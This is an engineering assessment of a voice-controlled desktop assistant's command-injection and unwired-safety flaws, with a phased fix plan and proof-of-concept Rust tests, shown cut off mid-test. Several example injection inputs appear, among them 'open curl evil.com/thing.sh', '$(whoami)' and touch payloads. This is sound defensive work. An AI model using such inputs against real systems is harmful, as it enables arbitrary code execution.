# Voice-Driven Desktop Automation — Assessment and Plan

**Date:** 2026-09-21 · **Code baseline:** `45b6ce8` · **Status:** assessment done, **no code changed**

This document explains, in plain language, what is wrong with Orion's voice-driven
PC control, what to build instead, and in what order.

- [1. The short version](#1-the-short-version)
- [2. What's broken](#2-whats-broken)
- [3. How it works today](#3-how-it-works-today)
- [4. What each platform can really do](#4-what-each-platform-can-really-do)
- [5. The full problem list](#5-the-full-problem-list)
- [6. What we're building](#6-what-were-building)
- [7. The plan](#7-the-plan)
- [8. How we'll know it works](#8-how-well-know-it-works)
- [9. Decisions I need from you](#9-decisions-i-need-from-you)
- [Appendix A — the proof](#appendix-a--the-proof)
- [Appendix B — where each claim comes from](#appendix-b--where-each-claim-comes-from)

---

## 1. The short version

**Orion's voice control doesn't work well because the part that decides *what to do* was never built.**

Instead of understanding commands, Orion uses a list of keyword matches. If your
sentence contains the word "calculator", it opens Calculator. If it starts with
"open ", it runs whatever follows as a program.

Three things follow from that:

1. **It's dangerous.** "open curl evil.com/thing.sh" actually runs `curl`. Proven, not
   guessed.
2. **It's incompetent.** "explain how a calculator works" opens Calculator and replies
   *"I have opened Calculator on your screen ready for your calculations."* Your question
   is never answered — Orion short-circuits the turn before the model ever sees it.
3. **It's blind.** Orion can't actually see your screen. On Mac and Linux it returns a
   hardcoded fake desktop. On Windows it lists real windows but makes up their positions
   and invents buttons that aren't there.

**The good news:** Orion already has a complete safety system — permission tiers,
confirmation popups, an audit log, a "don't trust content from the internet" firewall.
It's built, it's tested, and **it's not plugged into anything**. The fix is mostly
*connecting what's already there*, not writing new safety code.

**Where the work stands (2026-09-21):**

| Phase | What it does | State |
|---|---|---|
| 0 | Close the dangerous holes | **done** |
| 1 | Plug in the safety system | next |
| 2 | Understand commands (with semantic matching and tool calling) | |
| 3 | Actually see the screen — Windows and Linux first | |
| 4 | Honest actions | |
| 5 | Trustworthy voice | |
| 6 | One place to see it all | |

**Phase 0, in one line:** Orion may now only launch the ten applications on its
allowlist, `desktop_execute_plan` and the browser read commands sit behind the actions
switch, no shell is involved in any OS call, PowerShell and `SendKeys` injection are
closed, and CI now insists that every one of the 86 commands is either gated or
explained.

---

## 2. What's broken

I wrote 8 test programs and ran them against Orion's real code. **All 8 reproduced the
bug they were testing.** Full code and output are in [Appendix A](#appendix-a--the-proof).

### Bug 1 — You can run any program just by asking

Ask Orion to "open" something, and it runs it as a program — with arguments.

- "open notepad" → opens Notepad. Fine.
- "open curl http://example.com/x.sh" → **runs curl**.

On Linux this is `Command::new(program).args(args)` with your words plugged straight in.
On Windows it's `cmd /C start "" <your words>`, which re-reads your words as a command
line.

The only protection is a **35-character limit**. Not an allowlist. Not a check.

*Proof: tests 1, 2 and 4 — a file was created by the payload, every time.*

### Bug 2 — The safety system isn't connected to anything

`src-tauri/src/broker/` is 1,629 lines of the best-written code in the project. It has:

- five permission levels (read → reversible → destructive → system → never-allowed)
- a firewall separating what you typed from what a document or web page said
- confirmation popups with single-use, time-limited tickets
- a tamper-proof log of everything that happened
- safe path handling that can't escape the workspace

And `CapabilityBroker::evaluate` — the function that ties it all together — has **zero
call sites in the running app**. Nothing you do reaches the OS through it.

Worse, the confirmation popup's "execute" button doesn't execute anything. It returns a
text description of what *would* happen. So the "are you sure?" flow is a dead end.

*Proof: code search across the whole backend.*

### Bug 3 — One door was left unlocked

There are 8 commands that control the desktop. Seven check Orion's master
"actions on/off" switch. One doesn't:

**`desktop_execute_plan`** — run a list of desktop steps (launch, type, click, hotkey,
close). It doesn't check the switch. So with actions turned **off**, it still runs.

*Proof: automated scan of every command body.*

### Bug 4 — Orion acts on any sentence that mentions an app

There's no understanding of intent, just keyword matching. The word "calculator" alone
is enough — no verb required.

Ask "explain how a calculator works" and you get:

> I have opened **Calculator** on your screen ready for your calculations.

Calculator opens. Your question is never asked. Of 10 ordinary sentences I tested, **6
triggered a desktop action**.

*Proof: tests 3 and 8.*

### Bug 5 — Orion can't actually see your screen

| Platform | What it really does |
|---|---|
| **Windows** | Lists real open windows. But **makes up** their positions (a formula: `100 + i*30`), and **invents** a small fake control tree. Only Notepad and Calculator get fake buttons. |
| **macOS** | Returns a hardcoded fake desktop — the same three fake windows, every single time, on every Mac. |
| **Linux** | Same hardcoded fake desktop. |

So clicking "the Save button" clicks a made-up coordinate. Typing goes to a window
Orion *guessed* was focused (it guesses by list order, not by what's actually in front).

*Proof: code inspection; test 5 confirms an unknown button silently clicks `[200, 200]`.*

---

## 3. How it works today

```
you speak
   ↓
microphone captures audio
   ↓
voice activity detector says "someone is talking"  ← this is the only trigger
   ↓
Whisper transcribes it  →  plain text, no confidence score
   ↓
the same text box as typed input  ← voice and typing are identical from here on
   ↓
keyword matcher decides "is this a command?"
   ↓  yes
runs the command directly on the OS
   ↓
returns a canned answer and ends the turn  ← the AI model never sees your message
```

Four things to notice:

**The voice trigger is just noise detection.** There's no wake word ("Hey Orion"). Any
conversation in the room gets picked up, transcribed, and treated as an instruction.

**There's no confidence anywhere.** Whisper tells you how sure it is — Orion throws that
away. So a misheard word is indistinguishable from a correctly heard one.

**Voice and typing are treated identically.** The one flag that marks a message as
"voice" only controls whether Orion reads the reply aloud. Nothing else changes. So
voice gets no extra safety check — and no extra credit either.

**The keyword matcher guesses.** It can't tell a command from a question, so it guesses
based on which words appear.

---

## 4. What each platform can really do

This is the honest table. The current docs imply all three platforms work equally.

| | **Windows** | **macOS** | **Linux** |
|---|---|---|---|
| **See open windows** | Real list | Fake | Fake |
| **See window positions** | Made up | Fake | Fake |
| **See buttons/controls** | Invented | Fake | Fake |
| **Open an app** | Works | Works | Works — or runs anything |
| **Move mouse** | Works | **Does nothing** | **Does nothing** |
| **Type text** | Broken (see below) | **Does nothing** | **Does nothing** |
| **Press keys** | Works | **Does nothing** | **Does nothing** |
| **Close a window** | Works | **Does nothing** | Kills by text match |

**The mouse, typing and hotkey rows on Mac and Linux do nothing because they all call
`xdotool`** — an X11 Linux tool that doesn't exist on macOS and isn't installed on Linux
either. Orion isn't declared as depending on it anywhere.

And when `xdotool` isn't there, Orion **discards the error and reports success**. So you
get "Successfully typed 12 characters into active window" and nothing happened.

**Windows typing is broken too.** Two separate bugs:

- `+ ^ % ~ ( )` aren't escaped, so typing `1+1` sends Shift+1 then 1 → you get `11`.
- Text is pasted into a PowerShell command. `$(...)` still works as PowerShell, so typing
  `$(whoami)` *runs* it instead of typing it.

**Also worth knowing:** the "sandboxed browser" feature isn't a browser. It does an HTTP
request and scrapes the HTML into a fake accessibility tree. It never launches a
browser, never connects to Chrome's DevTools protocol, has no domain allowlist, and
creates none of the isolated profile the security doc promises.

---

## 5. The full problem list

Grouped by which layer needs fixing, so the right person touches the right thing.

**Phase 0 closed six of these.** They are marked below. The rest are Phase 1–6 work.

### Safety and permissions

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Arbitrary program execution | "open *anything*" runs it | test 1, 2, 4 | **fixed — allowlist** |
| `desktop_execute_plan` unguarded | Actions-off doesn't stop it | code | **fixed — gated** |
| Broker never called | Safety system is dead code | code |
| Confirmed tickets don't execute | The "yes" button does nothing | code |
| PowerShell injection | `'` and `$(...)` break out of the command | code | **fixed — escaped** |
| `pkill -f` on Linux | "close X" kills every process whose command line contains X | test 6 | **fixed — exact-title match** |
| Wrong permission levels | Launching an app is marked "destructive"; it's really "run a program" | code |
| Missing action types | "focus a window" and "close a window" have no permission level at all | code |
| Audit log lies | Every action is recorded as "allowed" *before* it runs, even if it fails | code |
| Internet firewall unused | The "don't trust web pages" firewall is never checked | code |

### Voice

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| No wake word | Room noise becomes a command | code |
| No speaker check | Can't tell you from the TV | code |
| No confidence | A misheard word acts exactly like a typed one | code |
| No alternatives | Can't pick between "calculator" and "calculation" | code |
| Voice = typing | No extra check for spoken commands | code |
| Two speech engines | Whisper and the browser's recognizer behave differently but look identical downstream | code |

### Understanding commands

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Keyword matching, not intent | Words, not meaning | code |
| Questions get hijacked | Your question is never answered | test 3, 8 |
| Length cap is the only guard | Not an allowlist | test 4 |
| Text to type found by marker words | "write down the notes and close it" types the whole tail | code |
| Arithmetic ignores order | `10 + 5 * 2` → **10** | test 7 |
| No multi-step plans | Can't say "and then also…" | code |
| No check-then-act | Never verifies anything worked | code |

### Seeing the screen

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Fake trees everywhere | Buttons are invented | code |
| Fake positions | Clicks land on a formula, not a control | code |
| Guessed active window | Uses list order, not what's in front | code |
| Unknown button → click `[200,200]` | No "not found" error | test 5 |
| Unstable references | Numbered by list position; open another window and they all shift | code |

### Doing things

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| "Success" means "we tried" | Reports done whether or not it worked | code |
| Fixed sleeps | Waits 300 ms, hopes the app is ready | code |
| Mac/Linux actions no-op silently | Reports success, does nothing | code | **partly fixed — now reports failure; still do not work (Phase 3/4)** |
| `xdotool` undeclared | Not installed, not documented, not depended on | code | **partly fixed — now detected and reported; still not a dependency (Phase 3)** |
| `SendKeys` escaping incomplete | `1+1` becomes `11` | code |
| Typing has no target | Types into whatever happens to be focused | code |

### Platforms

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Support claims are fiction | Only Windows can open apps; nobody can really see | above |
| No platform layer | `cfg(target_os)` blocks inside one function | code |
| macOS is a copy of Linux | macOS runs Linux-only tools | code |
| Wayland unsupported | Every interaction fails on modern Linux | code |

### Product

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Two disconnected surfaces | Manual panel and voice share nothing | code |
| No confirmation UI | The system can build a prompt; nothing displays it | code |
| Nothing says what happened | Voice actions are invisible | code |
| No history or undo | Can't see or reverse what Orion did | code |

### Testing

| Problem | Plain version | Proof | Fixed? |
|---|---|---|---|
| Green CI, live bugs | 640 Rust tests + 147 JS tests passed while all 8 bugs were live | — |
| Nothing tests real behaviour | Only pure functions are tested; the driver has zero tests | code |
| Can't test a desktop in CI | No display, no way to check effects | — |
| Gate list is hand-written | That's how Bug 3 slipped through | code | **fixed — now a partition over all 86 commands** |

---

## 6. What we're building

### The shape of it

```
you speak or type
   ↓
┌─────────────────────────────────┐
│ Voice gate                      │  wake word or push-to-talk
│ + confidence + speaker          │  → no gate, no command
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Understand the command          │  → Intent { verb, target, args }
│ (real intent, not keywords)     │     confidence, source
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Permission check                │  ← THIS IS THE EXISTING BROKER
│ 1. Is this from you?            │     (just needs plugging in)
│ 2. What level is this?          │
│ 3. Is this target allowed?      │
│ 4. Needs your confirmation?     │
│ 5. Log it                        │
└──────────────┬──────────────────┘
               ↓
      allowed    needs confirmation    refused
         ↓            ↓                  ↓
      do it      wait for you      say why not
                     ↓
                 you confirm
                     ↓
              do it — exactly once
               ↓
┌─────────────────────────────────┐
│ Platform layer                  │  one interface,
│ Windows / macOS / Linux         │  three real implementations
└──────────────┬──────────────────┘
               ↓
┌─────────────────────────────────┐
│ Check it actually happened      │  "launched" = the window exists
└──────────────┬──────────────────┘
               ↓
        report back + log it
```

### The rules that matter

**One gate.** Every action, from every source — typed, spoken, clicked, automatic —
goes through the same permission check. That check already exists.

**Confirmation happens exactly once.** Currently confirming a ticket does nothing.
The fix: a ticket can be claimed once and only once, and claiming it is what triggers
the action. A second click on "yes" does nothing and says so.

**Permission levels get corrected.** Some current levels are wrong:

| Action | Now | Should be | Why |
|---|---|---|---|
| Open an app (from the allowlist) | destructive | reversible | You can just close it again |
| Open an app (NOT in the allowlist) | — | **never allowed** | It's really "run a program" |
| Type into a window | destructive | destructive + extra care | Could be a password field |
| Focus a window | *(doesn't exist)* | reversible | — |
| Close a window | *(doesn't exist)* | destructive | Might lose unsaved work |
| Browser page fetch | read-only | **system** | It's a network request |
| Browser snapshot | read-only | **system** | Also a network request |

**Voice gets extra checks, not different permissions.** Same rules, higher bar:

- Spoken commands can **never** do a destructive thing without asking first.
- If Orion isn't confident what you said, it **asks** instead of acting.
- Without a wake word or push-to-talk, the microphone **doesn't record at all**.
- Every spoken action is announced before and after, with how sure Orion was.

**The app tells the truth.** If a platform can't see the screen, Orion says so *before*
you ask it to act — not after, by silently clicking nothing.

---

## 7. The plan

Each phase stands on its own and has its own done-condition.

### Phase 0 — Close the holes *(✅ done 2026-09-21)*

**What it was**

- Lock `desktop_execute_plan` behind the actions switch.
- Lock `browser_snapshot`, and stop `browser_status` making a network request.
- Replace the "any app" launcher with a real allowlist. Anything not on the list is
  **refused with a reason**.
- Stop `cmd /C` and `pkill -f`.
- Fix the six false claims in the security and state docs.
- Generate the list of gated commands instead of hand-writing it.

**What changed**

| Change | Where |
|---|---|
| New **allowlist** of 10 applications, with aliases, a refusal message that names what *is* available, and a `PATH` lookup that does not shell out to `which` | `src-tauri/src/automation/apps.rs` (new) |
| `launch_app` now resolves through the allowlist and refuses everything else. **No shell on any platform** — Windows spawns the executable directly, Linux resolves on `PATH`, macOS uses `open -a` | `automation/driver.rs` |
| The generic "open *X*" branch refuses anything off the allowlist, and refuses web addresses separately. A refusal says `executed: false` instead of pretending it opened something | `automation/mod.rs` |
| `cmd /C start "" <target>` → direct spawn. `pkill -f <target>` → `wmctrl -c` / `xdotool` exact-title match, or an honest error when neither is installed | `automation/driver.rs` |
| PowerShell injection closed: single quotes doubled for single-quoted literals, `$` escaped for double-quoted literals, so `$(...)` is typed instead of executed | `automation/driver.rs` |
| `SendKeys` metacharacters (`+ ^ % ~ ( ) [ ]`) escaped, so `1+1` types as `1+1` and not `11` | `automation/driver.rs` |
| Hotkeys validated against a list of known key names, and failures reported instead of discarded | `automation/driver.rs` |
| `desktop_execute_plan`, `browser_snapshot` and `desktop_snapshot` now sit behind the action opt-in | `src-tauri/src/lib.rs` |
| `browser_status` no longer re-navigates — it reads Orion's own state, so opening the browser panel no longer sends a request | `browser/driver.rs`, `browser/mod.rs` |
| Launch and close failures now produce an honest "I tried and could not" instead of a swallowed error and a false success | `automation/mod.rs` |
| The CI gate check is now a **partition**: every one of the 86 registered commands must either be gated or be listed in `DOES_NOT_ACT` with a reason. A new command that is neither fails the suite | `scripts/test-suite.mjs` |
| The six false documentation claims were corrected | `SECURITY.md`, `PROJECT-STATE.md`, `ARCHITECTURE.md` |

**Proof it works**

The partition check was verified against the bug it was written for: removing the gate
from `desktop_execute_plan` makes the suite fail with two named errors, and restoring
it makes the suite pass. That is the bug that previously passed CI.

**Done when** — all met:

- [x] The PoC tests 1, 2 and 4 now fail against the tree (they are permanent
      regression tests, inverted).
- [x] No command path reaches `Command::new` with unsanitised user text.
- [x] The gated-command list is generated, not hand-written; CI fails if a command is
      missing from it.
- [x] Every `SECURITY.md` / `PROJECT-STATE.md` claim is either true or removed.

**Still open from Phase 0** — these need a machine with a display and are Phase 3/4
work, not Phase 0 omissions:

- The Windows and Linux *actuation* paths are only exercised on Linux here. The
  escaping rules are unit-tested; the end-to-end behaviour is not yet observed on
  either platform.
- The macOS branch is unreachable on this machine and remains unverified. It is
  deferred under the platform decision, not claimed as working.


### Phase 1 — Plug in the safety system *(✅ done 2026-09-21)*

**What it was**

- Add the two missing action types (focus, close) and one for multi-step plans.
- Fix the permission levels.
- Make confirmations actually run the action, exactly once.
- Route all 8 desktop commands and the voice path through the permission check.
- Fix the audit log so it records what actually happened.

**What changed**

| Change | Where |
|---|---|
| The broker learned the capabilities it could not describe before: `DesktopFocusWindow`, `DesktopCloseWindow`, `DesktopWait`, and `DesktopPlan` (a typed list of steps) | `broker/tier.rs` |
| The permission levels were corrected: launching and focusing an app are **T1** (reversible), closing a window is **T2** (destructive), and browser navigate and snapshot are **T3** (they make a network request) | `broker/tier.rs` |
| A plan is priced as its **worst** step, and the confirmation prompt names **every** step, so a destructive step cannot hide behind a harmless one | `broker/tier.rs` |
| A ticket has a real life: `Pending → Claimed → Executed`, plus `Rejected` and `Expired`. The move to `Claimed` happens under the ticket lock, so a ticket can be claimed **once** | `broker/mod.rs` |
| `confirm_ticket` — which removed the ticket and returned a description of an action **without running it** — is gone. `claim_ticket` returns the action, and the command runs it | `broker/mod.rs`, `lib.rs` |
| One **executor** runs every approved capability. Nothing else may touch the desktop or the network. It re-checks the allowlist, so no route into it can bypass the list | `src-tauri/src/executor.rs` (new) |
| All 8 desktop commands, the browser commands, `web_search`, `browse_and_summarize` and the spoken desktop path now ask the broker first | `lib.rs` |
| The spoken desktop path **plans** instead of acting. It produces a list of steps, the broker prices that list, and the executor runs it. A spoken "close my window" now asks first | `automation/plan.rs` (new) |
| The audit table mismatch is fixed. The code wrote to `audit_log`; the schema only ever created `broker_audit_log`. Every write failed silently, so **nothing** was recorded — and the row was written *before* the action, so a failure was recorded as a success | `db.rs`, `lib.rs` |
| There is now **one** audit table. A test pins that `audit_log` does not exist and that the real one is writable | `db.rs` |
| A decision is never recorded into a discarded result. If the decision cannot be written, the action does not run. The *outcome* of an action is written after the action ran | `broker/mod.rs` |
| The frontend shows what the broker wants to do, in plain words, and asks. Allow once, or deny | `src/ActionConfirmation.jsx` (new) |
| The prompt is wired into the desktop panel, the browser panel and the chat. The chat raises it over `chat://confirmation` | `App.jsx`, `DesktopAutomationStudio.jsx`, `BrowserStudio.jsx` |
| A confirmed navigation leaves the page in a cache, so the browser panel can show it without making a second request | `browser/mod.rs`, `lib.rs` |

**Proof it works**

- `a_ticket_can_be_claimed_exactly_once` — the second confirmation is refused.
- `a_confirmed_action_runs_exactly_once` — the whole path, from the ticket to the
  executor to the audit trail, and the action cannot run twice.
- `there_is_exactly_one_audit_table_and_it_is_the_one_that_exists` — the schema
  defect cannot come back.
- The JavaScript suite checks, per command, that nothing reaches the browser or the
  desktop without going through the broker.

**Done when** — all met:

- [x] A destructive action asks first.
- [x] Confirming runs it once.
- [x] Confirming twice does nothing.
- [x] The log is accurate: it records the decision *and* the outcome, and a failure
      is recorded as a failure.
- [x] All 8 desktop commands, the browser commands and the spoken path go through
      one authorisation point.

**Still open from Phase 1**

- The confirmation prompt is a panel. The voice flow still needs to *ask out loud*
  and listen for the answer — that is Phase 5.
- The spoken path still matches keywords to work out what is wanted. It now asks
  before it acts, but it still guesses. That is Phase 2.

### Phase 2 — Make Orion understand commands

- Build a real intent step that produces a structured command, not a guess.
- Use the local model for anything ambiguous — but if it's unsure or unavailable, treat
  the message as normal chat. **Never fall through to acting on a guess.**
- Find targets properly (which app, which file, which window).
- Fix the arithmetic.

**Done when:** the 10 benign sentences cause zero actions; "explain how a calculator
works" gets answered by the model; `10 + 5 * 2` = 20.

### Phase 3 — Make Orion actually see

- One interface, two real implementations to begin with (Windows UI Automation, Linux
  AT-SPI). macOS is deferred, and the interface leaves room for it.
- Real positions, real buttons. If a platform can't do it, say so instead of faking it.
- Stable references that error out when stale, instead of clicking `[200, 200]`.
- **The browser becomes a browser.** Today it is an HTTP fetch that scrapes the HTML
  into a fake tree, and the browser panel falls back to a *synthesised page* when the
  real one cannot be fetched. Phase 3 replaces that with a real browser process, so
  "open the browser and search for X" has a browser to open — and the fallback page
  goes away with it.

**Done when:** a real Notepad window gives a real tree; two different desktops give two
different snapshots; an unknown button is an error.

### Phase 4 — Make the actions honest

- No shell commands. Pass arguments as arguments.
- Escape typing properly so `1+1` types as `1+1`.
- Replace fixed waits with real "is it ready yet?" checks.
- Report **done** only when it's actually done; report **failed** otherwise.

**Done when:** typing `1+1` gives `1+1`; typing `$(whoami)` gives those characters;
`pkill -f` is gone; a failed launch says it failed.

### Phase 5 — Make voice trustworthy

- Wake word or push-to-talk (your call — see below).
- Carry confidence and alternatives all the way through.
- Mark voice commands as voice, and apply the voice rules.
- Measure the real delay from "you stop talking" to "it happened".

**Done when:** room noise with the mic open does nothing; an unclear sentence asks
instead of acting; spoken destructive commands always confirm.

### Phase 6 — One place to see everything

- The manual panel and voice use the same pipeline — same confirmation, same history.
- Real confirmation dialogs showing what will happen.
- An action history you can look at, with undo where possible.

**Done when:** a voice command and a typed command produce identical records apart from
the source.

### Order

```
Phase 0  Close the holes           ← critical, do this first
Phase 1  Plug in safety            ← needs to exist before voice rules
Phase 2  Understand commands
Phase 3  See the screen     ─┐
Phase 4  Honest actions    ─┴─ can run in parallel
Phase 5  Trustworthy voice        ← needs Phase 1
Phase 6  One place to see it all
```

---

## 8. How we'll know it works

The 8 proof-of-concept tests become permanent tests that **fail on today's code**.

| # | Test | Asserts | Phase | State |
|---|---|---|---|---|
| 1 | `arbitrary_program_is_never_executed` | "open touch …" is refused, no file appears | 0 | done |
| 2 | `chat_path_cannot_execute_a_payload` | A payload in a normal sentence does nothing | 0 | done |
| 3 | `benign_mentions_are_not_actions` | The 10 ordinary sentences cause zero actions | 2 | |
| 4 | `unknown_app_is_refused_with_a_reason` | The allowlist replaces the length cap | 0 | done |
| 5 | `unknown_element_ref_is_an_error` | No `[200, 200]` fallback | 3 | |
| 6 | `close_does_not_pattern_kill` | Closing "x" doesn't kill unrelated processes | 4 | |
| 7 | `arithmetic_respects_precedence` | `10 + 5 * 2` → 20 | 2 | |
| 8 | `a_question_is_never_hijacked` | "explain how a calculator works" reaches the model | 2 | |

Tests 1, 2 and 4 now live in `src-tauri/src/automation/mod.rs` as
`mod phase0_regression`, inverted from the proof-of-concept code in Appendix A. The
rest are added as their phases land.

**Plus new checks for the new work:**

**Permissions**
- Actions off → every desktop action refused, including multi-step plans.
- Destructive action → asks first; confirming runs it once; confirming twice does nothing.
- Never confirmed → nothing happens.
- Blocked action → refused and logged.
- Content from a web page or document → refused.

**Voice**
- Mic open, no wake word, someone talking → nothing happens.
- Unclear sentence → asks, doesn't act.
- Spoken destructive command → always confirms.
- Typed vs spoken → same record apart from the source.

**Per platform**
- Windows: real window tree; typing `1+1` gives `1+1`; typing `$(whoami)` gives those
  characters.
- Linux/macOS: missing tool → honest error, not fake success.
- Anywhere: two different desktops give two different snapshots.

**How we'll test it:** every platform implements the same interface, so the same tests
run headless in CI against a fake desktop, and on a real machine against the real
thing. CI also gets a check that fails if `cmd /C`, `sh -c`, `pkill -f`, or a
user-supplied string inside a shell command ever reappears in the code.

**Existing gates must stay green:** formatting, clippy with `-D warnings`, 640 Rust
tests, 147 JS tests, lint, IPC contract, frontend build, dependency audit.

---

## 9. Decisions

### Confirmed by the product owner — 2026-09-21

| # | Decision | Outcome |
|---|---|---|
| **1** | **Wake word, or push-to-talk?** | **Push-to-talk first.** A wake word is a separate, later project. |
| **2** | **Which platforms?** | **Windows and Linux first.** macOS is added only if it turns out to be straightforward; it is not promised. |
| **3** | **Does a spoken destructive command need confirmation?** | **Yes — always**, from any source. |
| **4** | **Are multi-step commands allowed?** | **Yes**, but every step is checked and approved separately. |
| **5** | **Should desktop control have its own on/off switch?** | **Yes** — separate from "allow web search". |
| **6** | **What's good enough?** | Right action ≥ 95% on a fixed command list, and **zero** wrong actions on ordinary sentences. |

### Additional capabilities added to the plan

| # | Requirement | Where it lands | Notes |
|---|---|---|---|
| **A** | **"Open the browser and search for X" should work.** | Phase 2 (intent) + Phase 3 (a real browser) | Today the "browser" is an HTTP scrape that launches nothing, so there is no browser to open and no search box to type into. Both halves have to be built: a genuine browser process, and an intent that maps "open the browser and search for X" onto *launch browser* → *navigate to the search URL*. The search itself should go to a URL, not be typed into a page — no keystrokes, no screen scraping. |
| **B** | **Semantic matching, not just keywords.** | Phase 2 | The embedding model is already in the tree (`rag/embed.rs`, `bge-small-en-v1.5`). Intent matching should use it, so "let me jot something down" resolves to the notes intent without a keyword rule. Embedding similarity decides *whether* something is a command; the model then fills in the slots. A confidence floor below which nothing happens is part of this. |
| **C** | **Tool calling for capabilities.** | Phase 1 + Phase 2 | The model should be able to emit a structured tool call for a capability, the same way it will emit an `Intent`. That call goes through the permission check like every other action. This is the shape Phase 1's `ActionKind` machinery is already built for — the model produces a typed value, the broker decides. |

---

## 10. Platform commitment

The platform decision (**Windows and Linux first**) changes what the tree looks like in
Phase 3. Rather than three half-implementations, the plan is:

| Platform | Phase 3 scope | Backend |
|---|---|---|
| **Windows** | Full — real tree, real geometry, real actions | UI Automation (UI Automation clients) |
| **Linux** | Full — real tree via AT-SPI; synthetic input via `xdotool`, which becomes a **declared, detected** dependency | AT-SPI over `zbus` |
| **macOS** | **Deferred.** The backend trait exists, so it can be added without touching the rest. Until then Orion reports honestly that it cannot see the screen on macOS. | AX API (later) |

"Deferred" is the honest word, not "supported". The macOS branch of the current driver
is a copy of the Linux one and calls `xdotool`, which cannot exist on macOS — so it
never worked and nothing is lost by not pretending otherwise.


---

## Appendix A — the proof

Eight test programs, written against Orion's real code and run with
`cargo test --locked --lib`. **All 8 reproduced the bug they targeted.** They were
removed after the run; the code is below so you can re-run any of them.

Add to `src-tauri/src/automation/mod.rs`:

```rust
#[cfg(test)]
mod poc_tests {
    use super::*;
    use std::path::PathBuf;

    fn tmp_marker(name: &str) -> PathBuf {
        std::env::temp_dir().join(format!("orion-poc-{name}"))
    }

    /// TEST 1: "open <app>" runs an arbitrary program.
    #[tokio::test]
    async fn poc_1_launch_app_runs_an_arbitrary_program() {
        let marker = tmp_marker("poc1-exec");
        let _ = std::fs::remove_file(&marker);
        let mgr = OsAutomationManager::new();
        let _ = mgr.launch_app(&format!("touch {}", marker.display())).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(marker.exists(), "TEST 1 FAILED: arbitrary program did not execute");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 2: same thing, reached the way a user reaches it — normal chat.
    #[tokio::test]
    async fn poc_2_autonomous_hook_launches_arbitrary_program_from_a_sentence() {
        let marker = tmp_marker("poc2-exec");
        let _ = std::fs::remove_file(&marker);
        let mgr = OsAutomationManager::new();
        let res = detect_and_execute_desktop_action(&format!("open touch {}", marker.display()), &mgr).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(marker.exists(), "TEST 2 FAILED: the autonomous path did not execute the payload");
        assert!(res.is_some(), "TEST 2 FAILED: the hook did not fire");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 3: the detector fires on ordinary sentences.
    #[tokio::test]
    async fn poc_3_detector_fires_on_conversational_mentions() {
        let mgr = OsAutomationManager::new();
        let cases = [
            ("explain how a calculator works", true),
            ("the calc function in my code is wrong", true),
            ("show me the documents", true),
            ("what is a file manager used for", false),
            ("tell me about the terminal in Linux", false),
            ("open the file manager", true),
            ("write down the meeting notes", true),
            ("can you explain what a file explorer does", false),
            ("summarize the downloads folder contents", false),
            ("open downloads", true),
        ];
        let mut fired = Vec::new();
        let mut mismatch = Vec::new();
        for (phrase, expected) in cases {
            let r = detect_and_execute_desktop_action(phrase, &mgr).await;
            let did = r.is_some();
            if did { fired.push(phrase); }
            if did != expected { mismatch.push(format!("{phrase:?} fired={did} expected={expected}")); }
        }
        println!("TEST 3 fired on: {fired:?}");
        println!("TEST 3 mismatches: {mismatch:?}");
        assert!(fired.len() >= 5, "TEST 3: expected at least 5 false positives, got {fired:?}");
    }

    /// TEST 4: the only guard is a 35-character cap.
    #[tokio::test]
    async fn poc_4_the_only_guard_is_a_length_cap() {
        let mgr = OsAutomationManager::new();
        let payload = "touch /tmp/orion-poc-cap-check".to_string();
        assert!(payload.len() < 35, "payload must fit under the cap");
        let marker = tmp_marker("cap-check");
        let _ = std::fs::remove_file(&marker);
        let r = detect_and_execute_desktop_action(&format!("open touch {}", marker.display()), &mgr).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(r.is_some(), "TEST 4 FAILED: action did not fire");
        assert!(marker.exists(), "TEST 4 FAILED: payload under the length cap did not execute");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 5: an unknown button silently clicks [200, 200].
    #[tokio::test]
    async fn poc_5_unknown_element_ref_falls_back_to_a_fixed_coordinate() {
        let mgr = OsAutomationManager::new();
        let _ = mgr.snapshot().await;
        let res = mgr.click("@d99", None, None, None).await
            .expect("click must not fail on an unknown ref");
        assert!(res.contains("200, 200"), "TEST 5: expected the [200,200] fallback, got: {res}");
    }

    /// TEST 6: Linux close is a full-command-line pattern kill.
    #[tokio::test]
    async fn poc_6_close_window_uses_a_full_command_line_pattern_kill() {
        let mgr = OsAutomationManager::new();
        let marker = tmp_marker("poc6-victim");
        let _ = std::fs::remove_file(&marker);
        let _ = std::process::Command::new("sh")
            .arg("-c").arg(format!("sleep 30 # {}", marker.display())).spawn();
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
        let _ = mgr.close_window("orion-poc-poc6-victim").await;
        tokio::time::sleep(std::time::Duration::from_millis(500)).await;
        let survivors = std::process::Command::new("pgrep").args(["-f", "orion-poc-poc6-victim"]).output();
        let still_alive = survivors
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().split_whitespace().count())
            .unwrap_or(0);
        assert_eq!(still_alive, 0, "TEST 6: pkill -f did not kill the pattern-matched process");
    }

    /// TEST 7: arithmetic ignores operator order.
    #[test]
    fn poc_7_math_evaluator_ignores_operator_precedence() {
        let cases = [("10 + 5 * 2", 20.0), ("2 * 3 + 4", 10.0), ("100 - 20 - 5", 75.0)];
        let mut wrong = Vec::new();
        for (expr, expected) in cases {
            match evaluate_simple_math(expr) {
                Some((value, formula, _)) if (value - expected).abs() > f64::EPSILON =>
                    wrong.push(format!("{expr}: expected {expected}, got {value} (reported as '{formula}')")),
                None => wrong.push(format!("{expr}: expected {expected}, got None")),
                _ => {}
            }
        }
        println!("TEST 7 wrong: {wrong:?}");
        assert!(wrong.len() == 3, "TEST 7: expected all three to be wrong, got {wrong:?}");
    }

    /// TEST 8: a pure question is hijacked into a desktop action.
    #[tokio::test]
